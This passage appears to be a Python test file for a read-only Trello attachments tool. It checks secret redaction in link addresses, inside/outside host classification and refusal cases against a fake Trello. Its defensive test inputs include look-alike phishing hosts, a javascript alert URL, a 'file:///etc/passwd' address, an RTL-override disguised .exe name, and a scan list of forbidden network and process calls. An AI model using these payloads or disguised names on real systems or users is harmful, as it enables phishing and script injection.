"""Tests for the Trello attachments tool. Everything here runs against the made-up Trello or against a stand-in for
the network. NO REAL TRELLO IS CONTACTED, and no test needs a key or a token.

Run from the skill's folder:  python3 -B -m unittest discover -s tests
"""
import argparse
import contextlib
import hashlib
import inspect
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
import urllib.error
import urllib.parse
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
SKILL = os.path.dirname(HERE)
sys.path.insert(0, SKILL)
import attachments as tool  # noqa: E402
import fake_trello as fake  # noqa: E402

A = fake.aid
UPLOADS, LINKS, UNSTATED = list(range(1, 19)), [21, 22, 23, 24, 25, 26, 27, 28, 29, 31], [30]
V, H = "VALUE" + "123XYZ", "hidden" + "99"          # made-up values, written in two pieces so that a scanner for real secrets passes this file
PRETEND_KEY, PRETEND_TOKEN = "pretend" + "keyvalue" * 2, "pretend" + "tokenvalue" * 2


def put(path, data):
    with open(path, "w", encoding="utf-8") as f:
        f.write(data if isinstance(data, str) else json.dumps(data))


def files_in(folder):
    out = []
    for root, _, names in os.walk(folder):
        out += [os.path.relpath(os.path.join(root, n), folder) for n in names]
    return sorted(out)


class Base(unittest.TestCase):
    def setUp(self):
        self.temp = os.path.realpath(tempfile.mkdtemp(prefix="gtq-tatt-"))
        self.addCleanup(shutil.rmtree, self.temp, True)
        self.tr, self.out, self.dl = (os.path.join(self.temp, n) for n in ("TRELLO", "OUT", "DOWNLOADS"))
        for folder in (self.tr, self.out, self.dl):
            os.makedirs(folder)
        fake.FakeNet(self.tr, fake.default_state()).save()
        self.allow, self.inside = os.path.join(self.temp, "allow.json"), os.path.join(self.temp, "inside.json")
        put(self.allow, {"sandbox_boards": [fake.BOARD]})
        put(self.inside, {"inside_hosts": ["trello.com"]})
        self.index_path = os.path.join(self.out, "attachments.json")

    def run_tool(self, *argv):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            try:
                code = tool.main(list(argv))
            except SystemExit as stop:
                code = stop.code
        return code, buf.getvalue()

    def sync(self, *more, card=fake.SHORT, name="attachments", out=None):
        return self.run_tool("sync", "--source", "fake", "--card", card, "--allowlist", self.allow, "--inside", self.inside,
                             "--out-dir", out or self.out, "--name", name, "--state", self.tr, *more)

    def download(self, n, *more, downloads=None):
        return self.run_tool("download", "--source", "fake", "--index", self.index_path, "--id", A(n) if isinstance(n, int) else n, "--allowlist", self.allow,
                             "--downloads", downloads or self.dl, "--state", self.tr, *more)

    def index(self):
        with open(self.index_path, encoding="utf-8") as f:
            return json.load(f)

    def by_id(self):
        return {a["id"]: a for a in self.index()["attachments"]}

    def page(self):
        with open(os.path.join(self.out, "attachments.md"), encoding="utf-8") as f:
            return f.read()

    def received(self):
        return fake.FakeNet.open(self.tr).received()

    def edit(self, change):
        net = fake.FakeNet.open(self.tr)
        change(net.state)
        net.save()

    def row(self, state, n):
        return [a for a in state["attachments"] if a["id"] == A(n)][0]

    def log(self):
        path = os.path.join(self.dl, tool.LOG_NAME)
        if not os.path.exists(path):
            return []
        with open(path, encoding="utf-8") as f:
            return [json.loads(line) for line in f if line.strip()]

    def saved(self):
        return [n for n in files_in(self.dl) if n != tool.LOG_NAME]


# ------------------------------------------------------------------ a normal sync


class SyncRecordsEverything(Base):
    def test_every_attachment_is_in_the_index_with_what_trello_states(self):
        code, out = self.sync()
        self.assertEqual(code, 0, out)
        got, made = self.by_id(), {a["id"]: a for a in fake.default_state()["attachments"]}
        self.assertEqual(sorted(got), sorted(made))
        self.assertEqual(len(got), 29)
        for n in UPLOADS:
            m, g = made[A(n)], got[A(n)]
            self.assertEqual((g["name"], g["kind"], g["stated_type"], g["stated_size"]), (m["name"], "uploaded file", m["mimeType"], m["bytes"]), n)
            self.assertEqual(g["attached"], m["date"].replace(".000Z", "Z"), n)

    def test_kinds(self):
        self.sync()
        got = self.by_id()
        self.assertEqual([n for n in UPLOADS + LINKS + UNSTATED if got[A(n)]["kind"] == "uploaded file"], UPLOADS)
        self.assertEqual([n for n in UPLOADS + LINKS + UNSTATED if got[A(n)]["kind"] == "link"], LINKS)
        self.assertEqual(got[A(30)]["kind"], "not stated")

    def test_output_counts(self):
        code, out = self.sync()
        self.assertIn("ATTACHMENTS LISTED BY TRELLO: 29.", out)
        self.assertIn("UPLOADED FILES: 18. LINKS: 10. TRELLO DOES NOT SAY WHICH: 1.", out)
        self.assertIn("7 could be asked for, 11 would be refused. NONE WAS ASKED FOR.", out)
        self.assertIn("ADDRESSES RECORDED: 12. Inside: 2. OUTSIDE: 10. Cleaned before saving: 6. NONE WAS VISITED.", out)
        self.assertIn("RESULT: INDEX WRITTEN. 29 attachments recorded.", out)

    def test_one_line_per_attachment_in_the_output_with_its_kind_and_where(self):
        _, out = self.sync()
        got = self.by_id()
        for ident, a in got.items():
            lines = [line for line in out.split("\n") if line.strip().startswith(ident)]
            self.assertEqual(len(lines), 1, ident)
            self.assertIn(a["kind"], lines[0])
            self.assertIn(a["where"], lines[0])
            self.assertIn(a["if_asked_for"].split(":")[0], lines[0])
            self.assertIn(a["attached"], lines[0])

    def test_plain_link_targets_are_recorded(self):
        self.sync()
        got = self.by_id()
        self.assertEqual(got[A(21)]["target"], "https://drive.example.test/folders/customer-exports")
        self.assertEqual(got[A(22)]["target"], "https://trello.com/c/abcd1234/7-a-made-up-card")
        self.assertEqual(got[A(27)]["target"], "http://trello.com.evil.example/login")
        self.assertEqual(got[A(21)]["target_cut"], [])
        self.assertEqual(got[A(30)]["target"], "https://somewhere.example.test/x")

    def test_an_upload_held_by_trello_has_no_target(self):
        self.sync()
        for n in range(1, 18):
            self.assertIsNone(self.by_id()[A(n)]["target"])
            self.assertEqual(self.by_id()[A(n)]["where"], "held by Trello")

    def test_verdicts(self):
        self.sync()
        got = self.by_id()
        could = [n for n in UPLOADS if got[A(n)]["if_asked_for"].startswith("could be asked for")]
        self.assertEqual(could, [1, 2, 3, 4, 10, 11, 12])
        wants = {5: "the type", 6: "the size", 7: "the name", 8: "the name", 9: "the name", 13: "the type", 14: "the type", 15: "the type", 16: "the size", 17: "the type", 18: "the kind"}
        for n, check in wants.items():
            self.assertTrue(got[A(n)]["if_asked_for"].startswith("would be refused by %s: " % check), (n, got[A(n)]["if_asked_for"]))
        for n in LINKS:
            self.assertTrue(got[A(n)]["if_asked_for"].startswith("never downloaded: it is a link"), n)
        self.assertTrue(got[A(30)]["if_asked_for"].startswith("never downloaded: Trello does not say"))

    def test_the_files_own_name_is_recorded_when_it_differs(self):
        self.sync()
        got = self.by_id()
        self.assertEqual(got[A(14)]["file_name"], "setup.exe")
        self.assertIn("the file's own name", got[A(14)]["if_asked_for"])
        self.assertIsNone(got[A(1)]["file_name"])
        self.assertIn("the file's own name: `setup.exe`", self.page())

    def test_the_index_is_sorted_and_names_its_files_and_list(self):
        self.sync()
        index = self.index()
        idents = [a["id"] for a in index["attachments"]]
        self.assertEqual(idents, sorted(idents))
        self.assertEqual(index["files"], {"index": "attachments.json", "page": "attachments.md"})
        self.assertEqual(index["inside_hosts"], ["trello.com"])
        self.assertEqual((index["card"], index["board"], index["source"], index["format"]),
                         ({"id": fake.CARD, "short": fake.SHORT}, fake.BOARD, "fake", "trello-attachments/1"))

    def test_the_index_is_sorted_whatever_order_trello_lists_in(self):
        self.edit(lambda s: s["attachments"].reverse())
        self.sync()
        idents = [a["id"] for a in self.index()["attachments"]]
        self.assertEqual(idents, sorted(idents))
        self.assertEqual(len(idents), 29)

    def test_the_card_can_be_named_by_its_identifier(self):
        code, out = self.sync(card=fake.CARD)
        self.assertEqual(code, 0, out)
        self.assertIn("Card: %s" % fake.SHORT, out)

    def test_an_empty_card(self):
        self.edit(lambda s: s.update(attachments=[]))
        code, out = self.sync()
        self.assertEqual(code, 0)
        self.assertIn("RESULT: INDEX WRITTEN. 0 attachments recorded.", out)
        self.assertIn("The card has no attachments.", self.page())
        self.assertEqual(self.index()["attachments"], [])

    def test_one_attachment_is_singular(self):
        self.edit(lambda s: s.update(attachments=s["attachments"][:1]))
        _, out = self.sync()
        self.assertIn("1 attachment recorded.", out)
        self.assertIn("1 attachment: 1 uploaded file, 0 links, 0 where Trello does not say which. 0 point outside.", self.page())


class SyncFetchesAndVisitsNothing(Base):
    def test_two_requests_both_to_trello_both_gets_neither_for_contents(self):
        self.sync()
        self.assertEqual(self.received(), [{"host": fake.API_HOST, "method": "GET", "path": "/cards/%s" % fake.SHORT},
                                           {"host": fake.API_HOST, "method": "GET", "path": "/cards/%s/attachments" % fake.CARD}])

    def test_no_request_reached_any_other_host(self):
        self.sync()
        self.sync()
        self.assertEqual({r["host"] for r in self.received()}, {fake.API_HOST})
        self.assertFalse([r for r in self.received() if "download" in r["path"] or r["path"].count("/") > 3])

    def test_the_watcher_would_see_a_visit(self):
        net = fake.FakeNet.open(self.tr)
        status, body = net.request("drive.example.test", "GET", "/folders/customer-exports")
        self.assertEqual((status, body), (200, fake.ELSEWHERE))
        self.assertEqual(self.received()[-1]["host"], "drive.example.test")

    def test_only_the_index_and_its_page_are_written(self):
        self.sync()
        self.assertEqual(files_in(self.out), ["attachments.json", "attachments.md"])
        self.assertEqual(files_in(self.dl), [])
        self.assertEqual(files_in(self.temp), ["DOWNLOADS/.." if False else "OUT/attachments.json", "OUT/attachments.md", "TRELLO/fake-trello.json", "TRELLO/received.json", "allow.json", "inside.json"])

    def test_the_output_says_so(self):
        _, out = self.sync()
        self.assertIn("NO FILE WAS DOWNLOADED AND NO LINK WAS VISITED.", out)
        self.assertIn("Requests that ask for a file's contents: 0.", out)
        self.assertIn("Files in the folder given with --out-dir, before: 0. After: 2. New: attachments.json, attachments.md.", out)
        self.assertIn("Requests sent: 2, all to api.trello.test (the made-up Trello). Every one was a GET with no body", out)
        self.assertIn("/cards/{card}/attachments  x1", out)
        self.assertNotIn("/download", out)

    def test_a_second_sync_writes_nothing(self):
        self.sync()
        before = {n: tool.file_sum(os.path.join(self.out, n)) for n in files_in(self.out)}
        stamp = os.stat(self.index_path).st_mtime_ns
        code, out = self.sync()
        self.assertEqual(code, 0)
        self.assertIn("RESULT: INDEX UNCHANGED.", out)
        self.assertIn("neither was written", out)
        self.assertIn("before: 2. After: 2. New: none.", out)
        self.assertEqual(before, {n: tool.file_sum(os.path.join(self.out, n)) for n in files_in(self.out)})
        self.assertEqual(stamp, os.stat(self.index_path).st_mtime_ns)

    def test_the_output_prints_no_name_and_no_address(self):
        _, out = self.sync()
        for words in ("release-notes", "authorized_keys", "Shared drive", "drive.example.test", "customer-exports", "files.partner", "intranet", "evil.example", "setup.exe", "Quarterly"):
            self.assertNotIn(words, out)

    def test_a_changed_card_rewrites_the_index(self):
        self.sync()
        self.edit(lambda s: s["attachments"].pop())
        code, out = self.sync()
        self.assertIn("RESULT: INDEX WRITTEN. 28 attachments recorded.", out)
        self.assertEqual(len(self.index()["attachments"]), 28)

    def test_sync_has_no_code_that_asks_for_contents(self):
        source = inspect.getsource(tool.cmd_sync) + inspect.getsource(tool.one_attachment) + inspect.getsource(tool.read_listing) + inspect.getsource(tool.read_card)
        self.assertNotIn(".content(", source)
        self.assertNotIn("download", source.replace("NO FILE WAS DOWNLOADED", "").replace("never downloaded", "").replace("does not download", ""))

    def test_the_tool_builds_requests_in_one_place_from_trellos_address(self):
        with open(os.path.join(SKILL, "attachments.py"), encoding="utf-8") as f:
            source = f.read()
        built = [line.strip() for line in source.split("\n") if "urllib.request.Request(" in line]
        self.assertEqual(len(built), 1)
        self.assertTrue(built[0].startswith("request = urllib.request.Request(API + path + "), built[0])
        self.assertTrue(built[0].endswith('method="GET")'), built[0])
        self.assertEqual(tool.API, "https://api.trello.com/1")
        for word in ("urlopen", "requests.", '"POST"', '"PUT"', '"DELETE"', '"PATCH"', "socket", "webbrowser", "os.system", "os.startfile", "Popen"):
            self.assertNotIn(word, source, word)
        self.assertEqual(source.count("subprocess.run("), 1)          # Git, asked whether it ignores a folder

    def test_the_connection_cannot_be_given_a_host(self):
        self.assertEqual(list(inspect.signature(tool.Connection.get).parameters), ["self", "path", "params"])
        self.assertEqual(list(inspect.signature(tool.Connection.content).parameters), ["self", "card", "ident"])


class ThePage(Base):
    def test_one_row_per_attachment_beginning_with_its_identifier(self):
        self.sync()
        rows = [line for line in self.page().split("\n") if re.match(r"\| 80a0[0-9a-f]{20} \|", line)]
        self.assertEqual([r.split(" | ")[0].strip("| ") for r in rows], sorted(self.by_id()))
        for row in rows:
            a = self.by_id()[row.split(" | ")[0].strip("| ")]
            self.assertIn("| %s | `%s` |" % (a["kind"], a["stated_type"]), row)
            self.assertIn("| %s |" % a["attached"], row)

    def test_every_row_has_nine_cells_whatever_a_name_holds(self):
        def change(s):
            self.row(s, 1)["name"] = "a|b`c\nd.txt"
            self.row(s, 21)["url"] = "https://drive.example.test/a|b`c"
        self.edit(change)
        self.sync()
        for line in self.page().split("\n"):
            if line.startswith("| 80a0"):
                self.assertEqual(line.count("|"), 10, line)
        self.assertIn("`a¦b'c?d.txt`", self.page())
        self.assertIn("`https://drive.example.test/a¦b'c`", self.page())

    def test_no_address_can_be_clicked(self):
        self.sync()
        page = self.page()
        self.assertNotIn("](", page)
        self.assertNotIn("<http", page)
        outside_code = re.sub(r"`[^`\n]*`", "", page)
        self.assertNotIn("://", outside_code)
        self.assertNotIn("javascript:", outside_code)

    def test_outside_is_marked_and_counted(self):
        self.sync()
        page = self.page()
        self.assertEqual(page.count("| **OUTSIDE** |"), 10)
        self.assertEqual(page.count("| inside |"), 2)
        self.assertEqual(page.count("| held by Trello |"), 17)
        self.assertIn("29 attachments: 18 uploaded files, 10 links, 1 where Trello does not say which. 10 point outside.", page)

    def test_sizes_and_what_was_cut_are_shown(self):
        self.sync()
        page = self.page()
        self.assertIn("| 9.0 MB |", page)
        self.assertIn("| 57 bytes |", page)
        self.assertIn("(cut: a sign-in before the host)", page)
        self.assertIn("(changed or cut here)", page)
        self.assertIn("the list a person wrote (`trello.com`)", page)


# ------------------------------------------------------------------ a link's address


class LinksAreCleaned(Base):
    def test_no_made_up_secret_is_saved_or_shown(self):
        _, out = self.sync()
        everything = out + json.dumps(self.index()) + self.page()
        for secret in (fake.MADE_UP_ONE, fake.MADE_UP_TWO, fake.MADE_UP_SIGN_IN, fake.MADE_UP_SIGN_IN.split(":")[1], "ana:"):
            self.assertNotIn(secret, everything)

    def test_the_credential_link_keeps_what_is_not_secret(self):
        self.sync()
        a = self.by_id()[A(23)]
        self.assertEqual(a["target"], "https://files.partner.example/report?key=[REDACTED]&id=42&token=[REDACTED]")
        self.assertEqual(a["target_cut"], ["the value of a part named like a secret"])
        self.assertEqual(a["name"], a["target"])
        self.assertTrue(a["name_changed"])

    def test_a_sign_in_is_cut(self):
        self.sync()
        a = self.by_id()[A(24)]
        self.assertEqual(a["target"], "https://intranet.example.test/wiki/made-up-page")
        self.assertEqual(a["target_cut"], ["a sign-in before the host"])

    def test_what_is_not_a_web_address_is_not_kept(self):
        self.sync()
        got = self.by_id()
        self.assertEqual(got[A(25)]["target"], "javascript: [not a web address; the 16 characters after it are not kept]")
        self.assertEqual(got[A(26)]["target"], "data: [not a web address; the 37 characters after it are not kept]")
        self.assertNotIn("alert", json.dumps(self.index()))
        self.assertNotIn("PGI+", json.dumps(self.index()))
        self.assertEqual((got[A(25)]["where"], got[A(26)]["where"]), ("outside", "outside"))

    def test_an_address_that_cannot_be_read_is_outside(self):
        self.sync()
        a = self.by_id()[A(29)]
        self.assertEqual((a["target"], a["where"]), ("http://[an address that cannot be read; not kept]", "outside"))

    def test_inside_and_outside(self):
        self.sync()
        got = self.by_id()
        self.assertEqual([n for n in LINKS + UNSTATED + [18] if got[A(n)]["where"] == "inside"], [22, 28])
        self.assertEqual([n for n in LINKS + UNSTATED + [18] if got[A(n)]["where"] == "outside"], [21, 23, 24, 25, 26, 27, 29, 31, 30, 18])
        self.assertEqual(got[A(28)]["target"], "https://trello.com/b/madeup01/a-made-up-board")

    def test_a_look_alike_host_is_written_in_plain_letters_and_is_outside(self):
        self.sync()
        a = self.by_id()[A(31)]
        self.assertEqual(a["target"], "https://xn--trllo-0we.com/help")
        self.assertEqual(a["where"], "outside")
        self.assertTrue(a["target"].isascii())

    def test_the_list_decides(self):
        put(self.inside, {"inside_hosts": ["trello.com", "example.test"]})
        self.sync()
        got = self.by_id()
        self.assertEqual([n for n in LINKS + UNSTATED if got[A(n)]["where"] == "inside"], [21, 22, 24, 28, 30])
        self.assertEqual(self.index()["inside_hosts"], ["example.test", "trello.com"])

    def test_an_upload_whose_address_is_not_trellos(self):
        self.sync()
        a = self.by_id()[A(18)]
        self.assertEqual((a["kind"], a["target"], a["where"]), ("uploaded file", "https://downloads.elsewhere.example/statement.pdf", "outside"))

    def test_where_of(self):
        def where(url, hosts=("trello.com",)):
            return tool.where_of(tool.scrub_address(url), list(hosts))
        for url in ("https://trello.com/x", "https://sub.trello.com/x", "https://TRELLO.COM./x", "http://trello.com:8080/x", "https://a.b.trello.com"):
            self.assertEqual(where(url), "inside", url)
        for url in ("https://nottrello.com/x", "https://trello.com.evil.example/", "https://evil.example/trello.com", "https://evil.example/?u=trello.com", "https://trello.com@evil.example/",
                    "ftp://trello.com/x", "trello.com/x", "", None, "https://trello.co/x", "https://xn--trllo-0we.com/", "javascript://trello.com/%0aalert(1)", "//trello.com/x"):
            self.assertEqual(where(url), "outside", url)
        self.assertEqual(where("https://anything.example/"), "outside")
        self.assertEqual(where("https://anything.example/", ()), "outside")


class ScrubAddress(unittest.TestCase):
    def target(self, url, secrets=()):
        return tool.scrub_address(url, secrets)["target"]

    def test_names_that_are_cut_and_names_that_are_kept(self):
        for name in ("key", "api_key", "apikey", "TOKEN", "access_token", "sig", "X-Amz-Signature", "password", "passwd", "pwd", "client_secret", "auth", "Authorization",
                     "sessionid", "sid", "jwt", "code", "otp", "bearer", "private_token", "credential", "%6Bey", "pass"):
            self.assertEqual(self.target("https://h.example/p?%s=VALUE123" % name), "https://h.example/p?%s=[REDACTED]" % name, name)
        for name in ("id", "page", "q", "v", "ref", "lang", "tab"):
            self.assertEqual(self.target("https://h.example/p?%s=VALUE123" % name), "https://h.example/p?%s=VALUE123" % name, name)

    def test_every_secret_part_is_cut_and_order_is_kept(self):
        self.assertEqual(self.target("https://h.example/p?a=1&key" + "=K&b=2&token" + "=T&c=3"), "https://h.example/p?a=1&key=" + "[REDACTED]&b=2&token=" + "[REDACTED]&c=3")
        self.assertEqual(self.target("https://h.example/p?a=1;key=K;b=2"), "https://h.example/p?a=1;key=[REDACTED];b=2")
        self.assertEqual(self.target("https://h.example/p?key=K=K2&x"), "https://h.example/p?key=[REDACTED]&x")

    def test_the_part_after_a_hash(self):
        self.assertEqual(self.target("https://h.example/p#access_token" + "=T&state=1"), "https://h.example/p#access_token=" + "[REDACTED]&state=1")
        self.assertEqual(self.target("https://h.example/p#section-2"), "https://h.example/p#section-2")

    def test_sign_in_port_and_host(self):
        got = tool.scrub_address("https://User" + ":Word@Host.Example:8443/a/b?x=1")
        self.assertEqual(got, {"target": "https://host.example:8443/a/b?x=1", "host": "host.example", "cut": ["a sign-in before the host"], "web": True})
        self.assertEqual(self.target("https://onlyuser@h.example/"), "https://h.example/")
        self.assertEqual(self.target("http://[2001:db8::1]:8080/x"), "http://[2001:db8::1]:8080/x")
        self.assertEqual(tool.scrub_address("https://h.example./x")["host"], "h.example")

    def test_this_runs_own_values_are_cut_anywhere(self):
        got = tool.scrub_address("https://h.example/files/SECRETVALUE99/x?n=SECRETVALUE99", ["SECRETVALUE99"])
        self.assertEqual(got["target"], "https://h.example/files/[REDACTED]/x?n=[REDACTED]")
        self.assertIn("this run's own key or token", got["cut"])

    def test_what_is_not_kept(self):
        self.assertEqual(self.target("mailto:someone@example.invalid"), "mailto: [not a web address; the 23 characters after it are not kept]")
        self.assertEqual(self.target("file:///etc/passwd"), "file: [not a web address; the 13 characters after it are not kept]")
        self.assertEqual(self.target("www.example.test/x"), "[no scheme; 18 characters, not kept]")
        self.assertEqual(self.target("http://exa mple.test/x"), "http://[an address that cannot be read; not kept]")
        self.assertEqual(self.target("http:///nohost"), "http://[an address that cannot be read; not kept]")
        self.assertEqual(self.target("http://h.example:99999999/x"), "http://[an address that cannot be read; not kept]")
        for nothing in (None, "", "   ", 7, ["https://h.example"]):
            self.assertEqual(tool.scrub_address(nothing), {"target": None, "host": None, "cut": [], "web": False})

    def test_unseen_characters_and_length(self):
        for odd in ("https://h.example/a\u202eb\u200bc", "https://h.example/a b", "https://h.example/a\tb", "https://h.example/a\nb", "https://h.example/a\\b",
                    "https://h.example/a\ufe0fb", "https://h.example/a\uffa0b", "https://h.example/a\u00a0b"):
            self.assertEqual(tool.scrub_address(odd), {"target": "https://[an address that cannot be read; not kept]", "host": None,
                                                        "cut": ["everything but the scheme: it cannot be read"], "web": False}, odd)
        long = tool.scrub_address("https://h.example/" + "a" * 900)
        self.assertEqual(len(long["target"]), 500)
        self.assertIn("everything after 500 characters", long["cut"])

    def test_scrub_text(self):
        self.assertEqual(tool.scrub_text("see https://u:p@a.example/x?token=T and https://b.example/?key=K ok", 200), "see https://a.example/x?token=[REDACTED] and https://b.example/?key=[REDACTED] ok")
        self.assertEqual(tool.scrub_text("plain name.txt", 200), "plain name.txt")
        self.assertEqual(tool.scrub_text("x" * 300, 200), "x" * 200)
        self.assertEqual(tool.scrub_text("has VALUE77 in it", 200, ["VALUE77"]), "has [REDACTED] in it")
        self.assertEqual(tool.scrub_text("a\u200bb", 200), "a?b")
        self.assertIsNone(tool.scrub_text(None, 200))

    def test_nothing_is_contacted_to_clean_an_address(self):
        source = inspect.getsource(tool.scrub_address) + inspect.getsource(tool.scrub_pairs) + inspect.getsource(tool.scrub_text) + inspect.getsource(tool.where_of)
        for word in ("request", "open(", "socket", "conn", "get("):
            self.assertNotIn(word, source.replace("NOTHING HERE CONTACTS ANYTHING", ""), word)


# ------------------------------------------------------------------ what a sync refuses


class SyncRefuses(Base):
    def refused(self, words, *more, requests=None, **kw):
        code, out = self.sync(*more, **kw)
        self.assertEqual(code, 1, out)
        self.assertTrue(out.startswith("REFUSED: "), out)
        self.assertIn(words, out)
        self.assertIn("Nothing was changed in Trello: this tool can only read.", out)
        if requests is not None:
            self.assertIn("Requests sent to Trello before this refusal: %d." % requests, out)
            self.assertEqual(len(self.received()), requests)
        return out

    def test_a_board_not_on_the_allowlist(self):
        put(self.allow, {"sandbox_boards": ["80b000000000000000000009"]})
        self.refused("on a board that is not on the allowlist", requests=1)
        self.assertEqual(files_in(self.out), [])

    def test_a_card_that_is_not_there(self):
        self.refused("answered 404 for the card", card="nosuch01", requests=1)

    def test_a_card_reference_that_is_not_one(self):
        for ref in ("short", "../../x", "attach01/attachments", "80c00000000000000000000G", ""):
            self.refused("--card is a card's short link", card=ref, requests=0)

    def test_an_answer_about_another_card(self):
        self.edit(lambda s: s["card"].update(shortLink="other001"))
        with mock.patch.object(fake.FakeNet, "request", lambda net, host, method, path, params=None: (200, {"id": fake.CARD, "idBoard": fake.BOARD, "shortLink": "other001"})):
            self.refused("another card than the one asked for")

    def test_a_card_answer_that_cannot_be_used(self):
        for body in ({}, [], {"id": "x", "shortLink": fake.SHORT, "idBoard": fake.BOARD}, {"id": fake.CARD, "shortLink": 5, "idBoard": fake.BOARD}, {"id": fake.CARD, "shortLink": fake.SHORT}):
            with mock.patch.object(fake.FakeNet, "request", lambda net, host, method, path, params=None, body=body: (200, body)):
                self.refused("answer for the card could not be used")

    def test_a_listing_that_is_not_a_list(self):
        real = fake.FakeNet.request

        def answer(net, host, method, path, params=None):
            return (200, {"error": "x"}) if path.endswith("/attachments") else real(net, host, method, path, params)
        with mock.patch.object(fake.FakeNet, "request", answer):
            self.refused("is not a list (status 200)")
        self.assertEqual(files_in(self.out), [])

    def test_a_listing_refused_by_trello(self):
        real = fake.FakeNet.request

        def answer(net, host, method, path, params=None):
            return (500, {}) if path.endswith("/attachments") else real(net, host, method, path, params)
        with mock.patch.object(fake.FakeNet, "request", answer):
            self.refused("is not a list (status 500)")

    def test_one_attachment_listed_twice(self):
        self.edit(lambda s: s["attachments"].append(dict(s["attachments"][0])))
        self.refused("listed one attachment twice", requests=2)
        self.assertEqual(files_in(self.out), [])

    def test_an_attachment_without_an_identifier(self):
        for bad in ("7", None, "80A000000000000000000001", "../x"):
            self.edit(lambda s, bad=bad: s["attachments"][0].update(id=bad))
            self.refused("without an identifier that can be used")

    def test_an_index_of_another_card_is_left_alone(self):
        self.sync()
        index = self.index()
        index["card"]["id"] = "80c000000000000000000002"
        put(self.index_path, index)
        before = tool.file_sum(self.index_path)
        self.refused("is of another card, or was made from another Trello")
        self.assertEqual(before, tool.file_sum(self.index_path))

    def test_a_file_that_is_not_an_index_is_left_alone(self):
        for text in ("{}", "not json", json.dumps({"format": "trello-attachments/1", "card": {"id": fake.CARD}, "source": "fake", "attachments": [{"id": A(1)}]})):
            put(self.index_path, text)
            self.refused("is not one this tool wrote", requests=0)
            with open(self.index_path, encoding="utf-8") as f:
                self.assertEqual(f.read(), text)

    def test_a_page_that_is_not_ours_is_left_alone(self):
        put(os.path.join(self.out, "attachments.md"), "# My own notes\n")
        self.refused("is not a page this tool wrote", requests=0)
        with open(os.path.join(self.out, "attachments.md"), encoding="utf-8") as f:
            self.assertEqual(f.read(), "# My own notes\n")

    def test_links_in_place_of_the_files(self):
        victim = os.path.join(self.temp, "victim.txt")
        put(victim, "mine")
        os.symlink(victim, self.index_path)
        self.refused("is a link, a folder, or a file with a second name", requests=0)
        os.unlink(self.index_path)
        os.link(victim, self.index_path)
        self.refused("is a link, a folder, or a file with a second name", requests=0)
        with open(victim, encoding="utf-8") as f:
            self.assertEqual(f.read(), "mine")

    def test_names_and_folders(self):
        self.refused("--name is lower-case letters", name="../x", requests=0)
        self.refused("--name is lower-case letters", name="Attachments", requests=0)
        self.refused("--out-dir is not a folder that exists", out=os.path.join(self.temp, "nowhere"), requests=0)

    def test_lists_that_cannot_be_read(self):
        for bad in ("nope", {"inside_hosts": "trello.com"}, {"inside_hosts": ["Trello.com"]}, {"inside_hosts": ["com"]}, {"inside_hosts": ["https://trello.com"]}, {"inside_hosts": [".trello.com"]}, {"hosts": []}):
            put(self.inside, bad)
            self.refused("the list of inside hosts could not be read", requests=0)
        put(self.inside, {"inside_hosts": ["trello.com"]})
        for bad in ("nope", {"sandbox_boards": "x"}, {"sandbox_boards": ["short"]}, {}):
            put(self.allow, bad)
            self.refused("the allowlist could not be read", requests=0)

    def test_fake_needs_state(self):
        code, out = self.run_tool("sync", "--source", "fake", "--card", fake.SHORT, "--allowlist", self.allow, "--inside", self.inside, "--out-dir", self.out, "--name", "attachments")
        self.assertEqual(code, 1)
        self.assertIn("--source fake needs --state", out)

    def test_something_unforeseen_is_a_refusal_in_words(self):
        with mock.patch.object(tool, "render", side_effect=RuntimeError("boom")):
            code, out = self.sync()
        self.assertEqual(code, 1)
        self.assertIn("something it did not foresee (RuntimeError)", out)
        self.assertNotIn("Traceback", out)
        self.assertNotIn("boom", out)


class WhatTrelloLeavesOut(Base):
    def test_fields_that_are_missing_or_wrong_are_recorded_as_not_stated(self):
        def change(s):
            self.row(s, 1).update(date="yesterday", bytes=True, mimeType="")
            self.row(s, 2).update(date=None, bytes=-5, mimeType=None)
            self.row(s, 3).update(bytes=12.5, mimeType="image/png\u202egnp")
            self.row(s, 4).update(bytes="142", name=None)
            self.row(s, 21).update(url=None)
            self.row(s, 22).update(isUpload="false")
        self.edit(change)
        code, out = self.sync()
        self.assertEqual(code, 0, out)
        got = self.by_id()
        self.assertEqual((got[A(1)]["attached"], got[A(1)]["stated_size"], got[A(1)]["stated_type"]), (None, None, "none stated"))
        self.assertEqual((got[A(2)]["attached"], got[A(2)]["stated_size"], got[A(2)]["stated_type"]), (None, None, "none stated"))
        self.assertEqual((got[A(3)]["stated_size"], got[A(3)]["stated_type"]), (None, "[not a type; 13 characters, not kept]"))
        self.assertEqual((got[A(4)]["stated_size"], got[A(4)]["name"]), (None, ""))
        self.assertEqual((got[A(21)]["target"], got[A(21)]["where"]), (None, "outside"))
        self.assertEqual(got[A(22)]["kind"], "not stated")
        for n in (1, 2, 3, 4):
            self.assertTrue(got[A(n)]["if_asked_for"].startswith("would be refused by"), n)
        self.assertIn("| not stated | not stated |", self.page())
        self.assertIn("| nothing stated | **OUTSIDE** |", self.page())
        self.assertIn("no date", out)

    def test_dates_are_rewritten_in_utc(self):
        self.edit(lambda s: self.row(s, 1).update(date="2026-11-02T09:15:00.000+02:00"))
        self.sync()
        self.assertEqual(self.by_id()[A(1)]["attached"], "2026-11-02T07:15:00Z")
        self.assertEqual(tool.in_utc("2026-11-02T09:15:00Z"), "2026-11-02T09:15:00Z")
        self.assertIsNone(tool.in_utc(5))

    def test_a_name_with_something_unseen_is_changed_and_marked(self):
        self.edit(lambda s: self.row(s, 1).update(name="release\u202etxt.exe", fileName="release\u202etxt.exe"))
        self.sync()
        a = self.by_id()[A(1)]
        self.assertEqual((a["name"], a["name_changed"]), ("release?txt.exe", True))
        self.assertTrue(a["if_asked_for"].startswith("would be refused by the name"))

    def test_a_long_name_is_cut(self):
        self.edit(lambda s: self.row(s, 21).update(name="n" * 400))
        self.sync()
        self.assertEqual((len(self.by_id()[A(21)]["name"]), self.by_id()[A(21)]["name_changed"]), (200, True))

    def test_sizes_in_words(self):
        self.assertEqual([tool.size_text(n) for n in (0, 1023, 1024, 1536, 1048576, 9437184)], ["0 bytes", "1023 bytes", "1.0 KB", "1.5 KB", "1.0 MB", "9.0 MB"])


# ------------------------------------------------------------------ the checks, one by one


class TheChecks(unittest.TestCase):
    def refused(self, which, call, *args):
        with self.assertRaises(tool.Check) as caught:
            call(*args)
